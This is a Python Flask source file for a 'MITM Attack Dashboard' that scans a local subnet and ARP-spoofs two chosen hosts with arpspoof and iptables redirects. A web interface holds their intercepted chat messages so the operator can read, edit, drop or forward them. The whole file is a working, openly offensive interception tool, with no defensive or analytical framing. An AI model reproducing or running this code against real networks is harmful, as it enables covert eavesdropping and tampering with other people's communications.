#!/usr/bin/env python3
"""
MITM DASHBOARD - WITH MESSAGE EDITING
"""

from flask import Flask, request, jsonify, render_template_string
from datetime import datetime
from scapy.all import ARP, Ether, srp
import subprocess
import os
import requests as req
import socket  

app = Flask(__name__)

# ---------- State -------------------------------------------------------
attack_active = False
selected_sender = None
selected_receiver = None
intercepted_messages = []
pending_messages = []
arp_processes = []

# ========== AUTO-DETECT KALI IP ==========
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.connect(("8.8.8.8", 80))
KALI_IP = s.getsockname()[0]
s.close()
# =========================================

NETWORK_INTERFACE = "eth0"

# ----- Network Scanner ---------------------------------------------

def scan_network(network=None):
    if network is None:
        ip_parts = KALI_IP.split('.')
        network = f"{ip_parts[0]}.{ip_parts[1]}.{ip_parts[2]}.0/24"
    discovered = []
    try:
        arp_request = ARP(pdst=network)
        broadcast   = Ether(dst="ff:ff:ff:ff:ff:ff")
        packet      = broadcast / arp_request
        answered, _ = srp(packet, timeout=2, verbose=0, iface=NETWORK_INTERFACE)
        for sent, received in answered:
            discovered.append({
                'ip':  received.psrc,
                'mac': received.hwsrc
            })
    except Exception as e:
        print(f"[!] Scan error: {e}")
    return discovered

# ----- Attack Control ----------------------------------------

def start_attack():
    global attack_active, arp_processes
    if attack_active:
        return
    if not selected_sender or not selected_receiver:
        print("[!] Set targets before starting")
        return
    attack_active = True
    subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"], capture_output=True)
    os.system("iptables -t nat -F")
    os.system("iptables -t nat -A PREROUTING -p tcp --dport 5001 -j REDIRECT --to-port 5000")
    p1 = subprocess.Popen(["arpspoof", "-i", NETWORK_INTERFACE, "-t", selected_sender, selected_receiver],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    p2 = subprocess.Popen(["arpspoof", "-i", NETWORK_INTERFACE, "-t", selected_receiver, selected_sender],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    arp_processes = [p1, p2]
    print(f"[+] Attack STARTED | {selected_sender} → {selected_receiver}")

def stop_attack():
    global attack_active, arp_processes
    if not attack_active:
        return
    attack_active = False
    for p in arp_processes:
        p.terminate()
    arp_processes = []
    os.system("iptables -t nat -F")
    subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=0"], capture_output=True)
    print("[-] Attack STOPPED")

# ----- HTML Dashboard -------------------------

HTML_TEMPLATE = '''
<!DOCTYPE html>
<html>
<head>
    <title>MITM Dashboard</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body { background: #0a0a0a; color: #00ff00; font-family: monospace; padding: 20px; }
        .container { max-width: 1100px; margin: 0 auto; }

        h1 { color: #ff0000; text-align: center; padding: 20px 0; letter-spacing: 3px; }
        h2 { color: #00cc00; margin-bottom: 15px; font-size: 16px; }

        .panel {
            background: #111;
            border: 1px solid #1a1a1a;
            border-left: 3px solid #00ff00;
            border-radius: 6px;
            padding: 20px;
            margin: 15px 0;
        }

        .scan-bar { display: flex; gap: 10px; align-items: center; margin-bottom: 15px; }
        .scan-bar input { flex: 1; }
        .host-table { width: 100%; border-collapse: collapse; font-size: 13px; }
        .host-table th { text-align: left; padding: 8px 10px; border-bottom: 1px solid #00ff00; color: #00aa00; font-weight: normal; letter-spacing: 1px; }
        .host-table td { padding: 8px 10px; border-bottom: 1px solid #1a1a1a; }
        .host-table tr:hover td { background: #161616; }
        .kali-row td { color: #ffff00; }
        .ip-cell { color: #00ff00; font-weight: bold; }
        .mac-cell { color: #555; }

        .target-row { display: flex; gap: 20px; align-items: flex-end; flex-wrap: wrap; }
        .target-field label { display: block; color: #888; font-size: 12px; margin-bottom: 5px; }
        .target-field input { background: #0a0a0a; color: #00ff00; border: 1px solid #333; padding: 8px 12px; width: 200px; border-radius: 3px; font-family: monospace; }
        .target-field input:focus { outline: none; border-color: #00ff00; }

        .status-bar { padding: 12px 20px; border-radius: 4px; text-align: center; font-size: 15px; margin-bottom: 15px; letter-spacing: 1px; }
        .status-active   { background: #1a0000; color: #ff4444; border: 1px solid #ff0000; }
        .status-inactive { background: #001a00; color: #00cc00; border: 1px solid #005500; }

        .btn-start    { background: #005500; color: #00ff00; border: 1px solid #00ff00; padding: 10px 25px; cursor: pointer; border-radius: 4px; font-family: monospace; font-size: 14px; }
        .btn-stop     { background: #550000; color: #ff4444; border: 1px solid #ff0000; padding: 10px 25px; cursor: pointer; border-radius: 4px; font-family: monospace; font-size: 14px; margin-left: 10px; }
        .btn-set      { background: #222; color: #00ff00; border: 1px solid #444; padding: 10px 20px; cursor: pointer; border-radius: 4px; font-family: monospace; }
        .btn-sender   { background: #003300; color: #00ff00; border: 1px solid #00ff00; padding: 3px 10px; cursor: pointer; border-radius: 3px; font-family: monospace; font-size: 12px; }
        .btn-receiver { background: #000033; color: #4488ff; border: 1px solid #4488ff; padding: 3px 10px; cursor: pointer; border-radius: 3px; font-family: monospace; font-size: 12px; margin-left: 5px; }
        .btn-forward  { background: #004400; color: #00ff00; border: 1px solid #00aa00; padding: 6px 14px; cursor: pointer; border-radius: 3px; font-family: monospace; font-size: 12px; }
        .btn-drop     { background: #440000; color: #ff4444; border: 1px solid #aa0000; padding: 6px 14px; cursor: pointer; border-radius: 3px; font-family: monospace; font-size: 12px; margin-left: 6px; }
        .btn-forward:hover { background: #006600; }
        .btn-drop:hover    { background: #660000; }
        .btn-start:hover   { background: #007700; }
        .btn-stop:hover    { background: #770000; }
        .btn-set:hover     { border-color: #00ff00; }

        .pending-box {
            background: #0d0d00;
            border: 1px solid #aaaa00;
            border-left: 4px solid #ffff00;
            border-radius: 4px;
            padding: 14px;
            margin: 10px 0;
        }
        .pending-header { display: flex; justify-content: space-between; align-items: center; margin-bottom: 10px; }
        .pending-label  { color: #ffff00; font-size: 12px; font-weight: bold; letter-spacing: 1px; }
        .pending-meta   { color: #555; font-size: 11px; }

        .edit-row { display: flex; gap: 8px; align-items: center; margin-top: 8px; }
        .edit-input {
            flex: 1;
            background: #1a1a00;
            color: #ffff00;
            border: 1px solid #555500;
            padding: 8px 10px;
            border-radius: 3px;
            font-family: monospace;
            font-size: 13px;
        }
        .edit-input:focus { outline: none; border-color: #aaaa00; }

        .original-msg { color: #555; font-size: 12px; margin-bottom: 6px; }
        .original-msg span { color: #888; text-decoration: line-through; }

        .msg-box { padding: 12px; margin: 8px 0; border-radius: 4px; font-size: 13px; }
        .msg-blocked   { background: #110000; border-left: 3px solid #ff0000; }
        .msg-forwarded { background: #001100; border-left: 3px solid #00aa00; }
        .msg-edited    { background: #0d0d00; border-left: 3px solid #ffff00; }
        .msg-name   { color: #fff; font-weight: bold; }
        .msg-meta   { color: #555; font-size: 11px; }
        .msg-text   { color: #00cc00; margin: 5px 0; }
        .msg-edited-text { color: #ffff00; margin: 5px 0; }
        .msg-original    { color: #444; font-size: 11px; text-decoration: line-through; }

        .badge { display: inline-block; padding: 2px 8px; border-radius: 10px; font-size: 11px; margin-left: 8px; }
        .badge-pending { background: #aaaa0033; color: #ffff00; }
        .badge-log     { background: #ff000033; color: #ff4444; }

        .pulse { animation: pulse 1s infinite; }
        @keyframes pulse { 0%,100% { opacity:1; } 50% { opacity:0.4; } }

        .scan-empty   { color: #555; text-align: center; padding: 20px; }
        .scan-loading { color: #ffff00; padding: 10px 0; }
        .info { color: #444; font-size: 11px; margin-top: 8px; }

        ::-webkit-scrollbar { width: 4px; }
        ::-webkit-scrollbar-track { background: #111; }
        ::-webkit-scrollbar-thumb { background: #333; }
    </style>
</head>
<body>
<div class="container">

    <h1>&#x1F480; MITM ATTACK DASHBOARD</h1>

    <!-- SCANNER -->
    <div class="panel">
        <h2>&#x1F50D; Network Scanner</h2>
        <div class="scan-bar">
            <input type="text" id="networkRange" value="''' + '${network_range}' + '''">
            <button class="btn-set" onclick="scanNetwork()">&#x1F50D; Scan</button>
        </div>
        <div id="scanResults"><div class="scan-empty">No scan run yet</div></div>
        <p class="info">* Click → Sender or → Receiver to auto-fill targets</p>
    </div>

    <!-- TARGETS -->
    <div class="panel">
        <h2>&#x1F3AF; Target Configuration</h2>
        <div class="target-row">
            <div class="target-field">
                <label>SENDER IP</label>
                <input type="text" id="senderIp" placeholder="192.168.1.104">
            </div>
            <div class="target-field">
                <label>RECEIVER IP</label>
                <input type="text" id="receiverIp" placeholder="192.168.1.102">
            </div>
            <button class="btn-set" onclick="setTargets()">&#x2705; Save Targets</button>
        </div>
    </div>

    <!-- ATTACK CONTROL -->
    <div class="panel">
        <h2>&#x2694;&#xFE0F; Attack Control</h2>
        <div class="status-bar status-inactive" id="attackStatus">&#x26AB; ATTACK INACTIVE</div>
        <button class="btn-start" onclick="startAttack()">&#x25B6; START ATTACK</button>
        <button class="btn-stop"  onclick="stopAttack()">&#x25A0; STOP ATTACK</button>
    </div>

    <!-- INTERCEPT QUEUE -->
    <div class="panel">
        <h2>
            &#x26A1; Intercept Queue
            <span class="badge badge-pending pulse" id="pendingCount"></span>
        </h2>
        <p class="info" style="margin-bottom:12px;">
            * Messages are held here. Edit the text, then Forward or Drop.
        </p>
        <div id="pendingMessages">
            <div class="scan-empty">No messages in queue</div>
        </div>
    </div>

    <!-- MESSAGE LOG -->
    <div class="panel">
        <h2>
            &#x1F4DC; Message Log
            <span class="badge badge-log" id="msgCount"></span>
        </h2>
        <div id="messages">
            <div class="scan-empty">No messages yet</div>
        </div>
    </div>

</div>

<script>
    const KALI_IP = '{{ kali_ip }}';

    // ----- Scanner -------------------------
    function scanNetwork() {
        let range = document.getElementById('networkRange').value;
        document.getElementById('scanResults').innerHTML =
            '<div class="scan-loading">&#x23F3; Scanning ' + range + '...</div>';

        fetch('/scan', {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({network: range})
        })
        .then(r => r.json())
        .then(hosts => {
            if (!hosts.length) {
                document.getElementById('scanResults').innerHTML =
                    '<div class="scan-empty">No hosts found</div>';
                return;
            }
            let html = `<table class="host-table">
                <tr><th>IP ADDRESS</th><th>MAC ADDRESS</th><th>SET AS TARGET</th></tr>`;
            hosts.forEach(h => {
                let isKali = (h.ip === KALI_IP);
                html += `<tr class="${isKali ? 'kali-row' : ''}">
                    <td class="ip-cell">${h.ip}${isKali ? ' <span style="color:#ffff00;font-size:11px;">[this machine]</span>' : ''}</td>
                    <td class="mac-cell">${h.mac}</td>
                    <td>${!isKali ? `
                        <button class="btn-sender"   onclick="document.getElementById('senderIp').value='${h.ip}'">&#x2192; Sender</button>
                        <button class="btn-receiver" onclick="document.getElementById('receiverIp').value='${h.ip}'">&#x2192; Receiver</button>`
                        : '<span style="color:#555;font-size:11px;">—</span>'}
                    </td>
                </tr>`;
            });
            html += '</table>';
            document.getElementById('scanResults').innerHTML = html;
        });
    }

    // ----- Targets --------------------------------------
    function setTargets() {
        fetch('/set_targets', {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({
                sender:   document.getElementById('senderIp').value,
                receiver: document.getElementById('receiverIp').value
            })
        }).then(() => {
            let btns = document.querySelectorAll('.btn-set');
            btns.forEach(b => { if(b.textContent.includes('Save')) { b.textContent = '✓ Saved'; setTimeout(()=>b.textContent='✅ Save Targets',1500); }});
        });
    }

    // ------- Attack ------------------------------------
    function startAttack() { fetch('/start', {method:'POST'}).then(refreshStatus); }
    function stopAttack()  { fetch('/stop',  {method:'POST'}).then(refreshStatus); }

    // ---- Decision: Forward (optionally edited) or Drop -----------------------
    function forwardMsg(id) {
        let editedMsg = document.getElementById('edit_' + id).value;
        fetch('/decide', {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({id: id, action: 'forward', edited_msg: editedMsg})
        });
    }

    function dropMsg(id) {
        fetch('/decide', {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({id: id, action: 'drop'})
        });
    }

    // ------Refresh Status ----------------------------------
    function refreshStatus() {
        fetch('/status').then(r => r.json()).then(data => {
            let div = document.getElementById('attackStatus');
            if (data.active) {
                div.innerHTML = `&#x1F534; ATTACK ACTIVE &nbsp;|&nbsp; ${data.sender} &#x2192; ${data.receiver}`;
                div.className = 'status-bar status-active';
            } else {
                div.innerHTML = '&#x26AB; ATTACK INACTIVE';
                div.className = 'status-bar status-inactive';
            }
        });
    }

    // ----- Refresh Pending (with focus guard + ID diffing) ----------------------
    function refreshPending() {
        fetch('/pending').then(r => r.json()).then(data => {
            let count = document.getElementById('pendingCount');
            count.textContent = data.length + ' waiting';

            // KEY FIX 1: skip re-render if user is typing in any edit input
            const anyFocused = document.activeElement &&
                               document.activeElement.classList.contains('edit-input');
            if (anyFocused) return;

            if (!data.length) {
                document.getElementById('pendingMessages').innerHTML =
                    '<div class="scan-empty">No messages in queue</div>';
                return;
            }

            // KEY FIX 2: only re-render if the set of IDs has actually changed
            const currentIds = [...document.querySelectorAll('[id^="pending_"]')]
                                .map(el => el.id.replace('pending_', ''));
            const newIds     = data.map(m => m.id);
            const sameSet    = currentIds.length === newIds.length &&
                               newIds.every(id => currentIds.includes(id));
            if (sameSet) return;

            let html = '';
            data.forEach(m => {
                html += `<div class="pending-box" id="pending_${m.id}">
                    <div class="pending-header">
                        <span class="pending-label">&#x26A1; INTERCEPTED</span>
                        <span class="pending-meta">[${m.time}] from ${m.src_ip}</span>
                    </div>
                    <div class="original-msg">
                        Original: <span>${m.original_msg}</span>
                    </div>
                    <div class="edit-row">
                        <input class="edit-input" id="edit_${m.id}"
                            value="${m.original_msg}"
                            placeholder="Edit message before forwarding...">
                    </div>
                    <div style="margin-top:10px; display:flex; align-items:center; gap:10px;">
                        <strong style="color:#fff;">${m.name}</strong>
                        <button class="btn-forward" onclick="forwardMsg('${m.id}')">&#x2192; Forward</button>
                        <button class="btn-drop"    onclick="dropMsg('${m.id}')">&#x1F6AB; Drop</button>
                        <span style="color:#555; font-size:11px;">Edit the field above before forwarding</span>
                    </div>
                </div>`;
            });
            document.getElementById('pendingMessages').innerHTML = html;
        });
    }

    // ----------------Refresh Log --------------------------
    function refreshLog() {
        fetch('/messages').then(r => r.json()).then(data => {
            document.getElementById('msgCount').textContent = data.length + ' total';

            if (!data.length) {
                document.getElementById('messages').innerHTML =
                    '<div class="scan-empty">No messages yet</div>';
                return;
            }

            let html = '';
            data.slice().reverse().forEach(m => {
                if (m.action === 'dropped') {
                    html += `<div class="msg-box msg-blocked">
                        <span class="msg-name">${m.name}</span>
                        <span class="msg-meta"> [${m.time}] from ${m.src_ip}</span><br>
                        <div class="msg-text">${m.original_msg}</div>
                        <div style="color:#ff4444;font-size:11px;">&#x1F6AB; DROPPED</div>
                    </div>`;
                } else if (m.action === 'forwarded_edited') {
                    html += `<div class="msg-box msg-edited">
                        <span class="msg-name">${m.name}</span>
                        <span class="msg-meta"> [${m.time}] from ${m.src_ip}</span><br>
                        <div class="msg-original">Original: ${m.original_msg}</div>
                        <div class="msg-edited-text">&#x270F;&#xFE0F; Edited: ${m.edited_msg}</div>
                        <div style="color:#ffff00;font-size:11px;">&#x2192; FORWARDED (edited)</div>
                    </div>`;
                } else {
                    html += `<div class="msg-box msg-forwarded">
                        <span class="msg-name">${m.name}</span>
                        <span class="msg-meta"> [${m.time}] from ${m.src_ip}</span><br>
                        <div class="msg-text">${m.original_msg}</div>
                        <div style="color:#00aa00;font-size:11px;">&#x2705; FORWARDED (unmodified)</div>
                    </div>`;
                }
            });
            document.getElementById('messages').innerHTML = html;
        });
    }

    setInterval(() => {
        refreshStatus();
        refreshPending();
        refreshLog();
    }, 1000);

    refreshStatus();
    refreshPending();
    refreshLog();
</script>
</body>
</html>
'''

# ----------Routes -------------------------------

@app.route('/')
def index():
    ip_parts = KALI_IP.split('.')
    network_range = f"{ip_parts[0]}.{ip_parts[1]}.{ip_parts[2]}.0/24"
    return render_template_string(HTML_TEMPLATE.replace('${network_range}', network_range), kali_ip=KALI_IP)

@app.route('/scan', methods=['POST'])
def scan():
    data = request.json or {}
    network = data.get('network')
    if not network:
        ip_parts = KALI_IP.split('.')
        network = f"{ip_parts[0]}.{ip_parts[1]}.{ip_parts[2]}.0/24"
    results = scan_network(network)
    print(f"[+] Scan found {len(results)} hosts")
    return jsonify(results)

@app.route('/set_targets', methods=['POST'])
def set_targets():
    global selected_sender, selected_receiver
    data = request.json
    selected_sender   = data.get('sender')
    selected_receiver = data.get('receiver')
    print(f"[*] Targets → Sender: {selected_sender} | Receiver: {selected_receiver}")
    return jsonify({'status': 'ok'})

@app.route('/start', methods=['POST'])
def start():
    start_attack()
    return jsonify({'status': 'started'})

@app.route('/stop', methods=['POST'])
def stop():
    stop_attack()
    return jsonify({'status': 'stopped'})

@app.route('/status')
def status():
    return jsonify({
        'active':   attack_active,
        'sender':   selected_sender,
        'receiver': selected_receiver
    })

@app.route('/pending')
def pending():
    return jsonify(pending_messages)

@app.route('/messages')
def messages():
    return jsonify(intercepted_messages[-100:])

@app.route('/send', methods=['POST', 'OPTIONS'])
def intercept():
    if request.method == 'OPTIONS':
        return '', 200

    try:
        data = request.json
        if not data:
            return jsonify({'status': 'ok'}), 200

        client_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
        print(f"[>] Packet from {client_ip}: {data.get('name')}: {data.get('msg')}")

        if attack_active and selected_sender and client_ip == selected_sender:
            msg_id = f"{datetime.now().timestamp()}"
            pending_messages.append({
                'id':           msg_id,
                'name':         data.get('name', 'Unknown'),
                'original_msg': data.get('msg', ''),
                'time':         datetime.now().strftime('%H:%M:%S'),
                'src_ip':       client_ip
            })
            print(f"[!] Held in queue: {data.get('msg')}")
            return jsonify({'status': 'ok'}), 200

        else:
            try:
                req.post(f"http://{selected_receiver}:5001/send", json=data, timeout=3)
                return jsonify({'status': 'forwarded'}), 200
            except Exception as e:
                print(f"[!] Forward failed: {e}")
                return jsonify({'status': 'forward_error'}), 502

    except Exception as e:
        print(f"[!] Error: {e}")
        return jsonify({'status': 'error'}), 500


@app.route('/decide', methods=['POST'])
def decide():
    global pending_messages

    data      = request.json
    msg_id    = data.get('id')
    action    = data.get('action')
    edited    = data.get('edited_msg', '')

    msg = next((m for m in pending_messages if m['id'] == msg_id), None)
    if not msg:
        return jsonify({'status': 'not_found'}), 404

    pending_messages = [m for m in pending_messages if m['id'] != msg_id]

    if action == 'forward':
        is_edited = (edited.strip() != msg['original_msg'].strip())
        payload   = {'name': msg['name'], 'msg': edited if is_edited else msg['original_msg']}

        try:
            req.post(f"http://{selected_receiver}:5001/send", json=payload, timeout=3)
            log_action = 'forwarded_edited' if is_edited else 'forwarded'
            print(f"[>] Forwarded ({'edited' if is_edited else 'original'}): {payload['msg']}")
        except Exception as e:
            print(f"[!] Forward failed: {e}")
            log_action = 'forwarded_edited' if is_edited else 'forwarded'

        intercepted_messages.append({
            'name':         msg['name'],
            'original_msg': msg['original_msg'],
            'edited_msg':   edited,
            'action':       log_action,
            'time':         msg['time'],
            'src_ip':       msg['src_ip']
        })

    elif action == 'drop':
        print(f"[x] Dropped: {msg['original_msg']}")
        intercepted_messages.append({
            'name':         msg['name'],
            'original_msg': msg['original_msg'],
            'edited_msg':   '',
            'action':       'dropped',
            'time':         msg['time'],
            'src_ip':       msg['src_ip']
        })

    return jsonify({'status': 'ok'})


@app.route('/get_msgs', methods=['GET'])
def get_msgs():
    return jsonify([])


# --------------Startup ------------------------------

def cleanup():
    if attack_active:
        stop_attack()

if __name__ == '__main__':
    import atexit
    atexit.register(cleanup)

    print("\n" + "="*55)
    print("  MITM DASHBOARD — Message Edit Edition")
    print("="*55)
    print(f"  Kali IP (auto-detected): {KALI_IP}")
    print(f"  Interface: {NETWORK_INTERFACE}")
    print("\n  Workflow:")
    print("  1. Scan → set Sender + Receiver → Start Attack")
    print("  2. Messages appear in Intercept Queue")
    print("  3. Edit text in the field → Forward  OR  Drop")
    print("="*55 + "\n")

    app.run(host='0.0.0.0', port=5000, debug=False)
